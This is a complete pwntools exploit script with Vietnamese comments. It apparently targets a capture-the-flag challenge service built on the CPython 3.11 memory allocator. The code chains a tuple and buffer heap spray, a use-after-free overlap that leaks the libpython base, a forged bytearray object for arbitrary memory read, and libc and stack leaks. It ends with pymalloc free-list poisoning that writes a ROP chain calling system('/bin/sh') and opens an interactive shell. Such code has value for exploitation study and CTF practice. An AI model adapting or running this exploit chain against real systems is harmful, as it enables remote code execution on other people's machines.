#!/usr/bin/env python3
from pwn import *

context.log_level = 'info'
context.arch = 'amd64'

# Thay bằng file binary thực tế của bạn
libpy = ELF('./python3.11', checksec=False)
libc = ELF('./libc.so.6', checksec=False)

p = remote('127.0.0.1', 1337)

def prepare(size):
    p.sendlineafter(b"Choice: ", b"1")
    p.sendlineafter(b"Size: ", str(size).encode())

def grow(idx, new_size):
    p.sendlineafter(b"Choice: ", b"2")
    p.sendlineafter(b"Index: ", str(idx).encode())
    p.sendlineafter(b"New Size: ", str(new_size).encode())

def write_byte(idx, offset, val):
    p.sendlineafter(b"Choice: ", b"3")
    p.sendlineafter(b"Index: ", str(idx).encode())
    p.sendlineafter(b"Offset: ", str(offset).encode())
    p.sendlineafter(b"Value (byte): ", str(val).encode())

def read_byte(idx, offset):
    p.sendlineafter(b"Choice: ", b"4")
    p.sendlineafter(b"Index: ", str(idx).encode())
    p.sendlineafter(b"Offset: ", str(offset).encode())
    p.recvuntil(b"Read: ")
    return int(p.recvline().strip(), 16)

def reveal(idx):
    p.sendlineafter(b"Choice: ", b"5")
    p.sendlineafter(b"Index: ", str(idx).encode())
    p.recvuntil(b"Revealed: ")
    return int(p.recvline().strip(), 16)

def store(val):
    p.sendlineafter(b"Choice: ", b"6")
    p.sendlineafter(b"Value: ", str(val).encode())

def retrieve(idx):
    p.sendlineafter(b"Choice: ", b"7")
    p.sendlineafter(b"Index: ", str(idx).encode())
    p.recvuntil(b"Restored: ")
    line = p.recvline().strip()
    return eval(line.decode('ascii'))[0]

def write_payload(idx, offset, data):
    for i, b in enumerate(data):
        write_byte(idx, offset + i, b)

# ==========================================
# GIAI ĐOẠN 1: DUAL-SPRAY (RẢI THẢM KÉP)
# ==========================================
log.info("1. Đang vắt kiệt Tuple free_list (2000 items)...")
count = 2000
payload = b"".join([b"6\n1\n" for _ in range(count)])
p.send(payload)
for _ in range(count):
    p.recvuntil(b"Stored ")
    p.recvline()

log.info("2. Rải thảm 10 Buffers (32-byte) và 10 Buffers (48-byte)...")
for i in range(10): prepare(24)      # Ép vào pool 32-byte
for i in range(10, 20): prepare(40)  # Ép vào pool 48-byte

log.info("3. Giải phóng toàn bộ 20 Buffers...")
# Dùng size 200 để nới rộng không gian ghi (bypass lỗi offset out of bounds)
for i in range(20): grow(i, 200)

log.info("4. Tạo 20 Tuples để chiếm các chunks vừa free...")
for i in range(20): store(1)

# ==========================================
# GIAI ĐOẠN 2: DÒ TÌM OVERLAP CÓ ĐỘ CHÍNH XÁC CAO
# ==========================================
log.info("Đang dò tìm Buffer đã trúng đích (Quét cả 2 pools)...")
target_buf = -1
target_offset = -1

for i in range(20):
    # --- Check trường hợp Tuple KHÔNG có GC Header (offset 8) ---
    val8 = 0
    for j in range(8): val8 |= (read_byte(i, 8 + j) << (j * 8))
    base8 = val8 - libpy.symbols['PyTuple_Type']
    # Điều kiện nghiêm ngặt: Phải là địa chỉ lớn và tròn page (đuôi 000)
    if base8 > 0x10000000000 and (base8 & 0xfff) == 0:
        target_buf = i
        target_offset = 24  # ob_item[0] nằm ở offset 24
        libpy.address = base8
        log.success(f"Tuple (Không GC Header) tìm thấy tại Buffer {i}!")
        break

    # --- Check trường hợp Tuple CÓ GC Header (offset 24) ---
    val24 = 0
    for j in range(8): val24 |= (read_byte(i, 24 + j) << (j * 8))
    base24 = val24 - libpy.symbols['PyTuple_Type']
    if base24 > 0x10000000000 and (base24 & 0xfff) == 0:
        target_buf = i
        target_offset = 40  # ob_item[0] bị đẩy lùi về offset 40
        libpy.address = base24
        log.success(f"Tuple (Có GC Header) tìm thấy tại Buffer {i}!")
        break

if target_buf == -1:
    log.error("Vẫn không tìm thấy Tuple! Khả năng cao do nhiễu môi trường, chạy lại 1 lần nữa là ăn!")
    exit(1)

log.success(f"Libpython base chuẩn: {hex(libpy.address)}")

# ==========================================
# GIAI ĐOẠN 3: FAKE OBJECT VÀ ĐỌC BỘ NHỚ
# ==========================================
log.info("Thiết lập God Mode (Fake Object)...")
prepare(0x100) # buf 20
fake_obj_addr = reveal(20)

# Cấu trúc Fake PyByteArrayObject
payload = p64(1)
payload += p64(libpy.symbols['PyByteArray_Type'])
payload += p64(0x100)
payload += p64(0x100)
payload += p64(libpy.got['puts']) # ob_bytes
payload += p64(libpy.got['puts']) # ob_start
payload += p64(0)
write_payload(20, 0, payload)

# Ghi đè trực tiếp ob_item[0] dựa vào offset đã quét được
write_payload(target_buf, target_offset, p64(fake_obj_addr))

target_vault_idx = -1
for i in range(2000, 2020):
    res = retrieve(i)
    if type(res) == bytearray:
        target_vault_idx = i
        break

if target_vault_idx == -1:
    log.error("Không tìm thấy Tuple bị đột biến! Lỗi cấu trúc bộ nhớ.")
    exit(1)

log.success(f"Tuple bị đột biến nằm ở index {target_vault_idx} trong vault!")

def arb_read(addr, size=0x100):
    write_payload(20, 0x20, p64(addr))
    write_payload(20, 0x28, p64(addr))
    write_payload(20, 0x10, p64(size))
    return bytes(retrieve(target_vault_idx))

# ==========================================
# GIAI ĐOẠN 4: LEAK LIBC VÀ STACK
# ==========================================
log.info("Quét bộ nhớ lấy Libc và Stack...")
puts_addr = u64(arb_read(libpy.got['puts'], 8).ljust(8, b'\x00'))
libc.address = puts_addr - libc.symbols['puts']
log.success(f"Libc base: {hex(libc.address)}")

stack_addr = u64(arb_read(libc.symbols['environ'], 8).ljust(8, b'\x00'))
log.success(f"Stack (environ): {hex(stack_addr)}")

stack_dump = arb_read(stack_addr - 0x200, 0x200)
ret_offset = None
for i in range(len(stack_dump)-8, -1, -8):
    val = u64(stack_dump[i:i+8])
    if libc.sym.get('__libc_start_main', 0) < val < libc.sym.get('__libc_start_main', 0) + 0x200 or \
       libc.sym.get('__libc_start_call_main', 0) < val < libc.sym.get('__libc_start_call_main', 0) + 0x200:
        ret_offset = i
        break

if ret_offset is None:
    log.error("Không tìm thấy Return Address trên stack!")
    exit(1)

ret_addr_on_stack = (stack_addr - 0x200) + ret_offset
log.success(f"Return address của main trên stack: {hex(ret_addr_on_stack)}")

# ==========================================
# GIAI ĐOẠN 5: PYMALLOC POISONING ĐỂ RCE
# ==========================================
log.info("Pymalloc Poisoning & RCE...")
prepare(0x38) # buf 21
prepare(0x38) # buf 22
grow(22, 200)

write_payload(22, 0, p64(ret_addr_on_stack))

prepare(0x38) # buf 23
prepare(0x38) # buf 24 (Rơi thẳng vào stack)

rop = ROP(libc)
rop.raw(rop.ret.address)
rop.system(next(libc.search(b'/bin/sh\x00')))

write_payload(24, 0, rop.chain())

log.success("Đã ghi đè ROP thành công. Gõ lệnh tẹt ga nhé!")
p.sendlineafter(b"Choice: ", b"8")
p.interactive()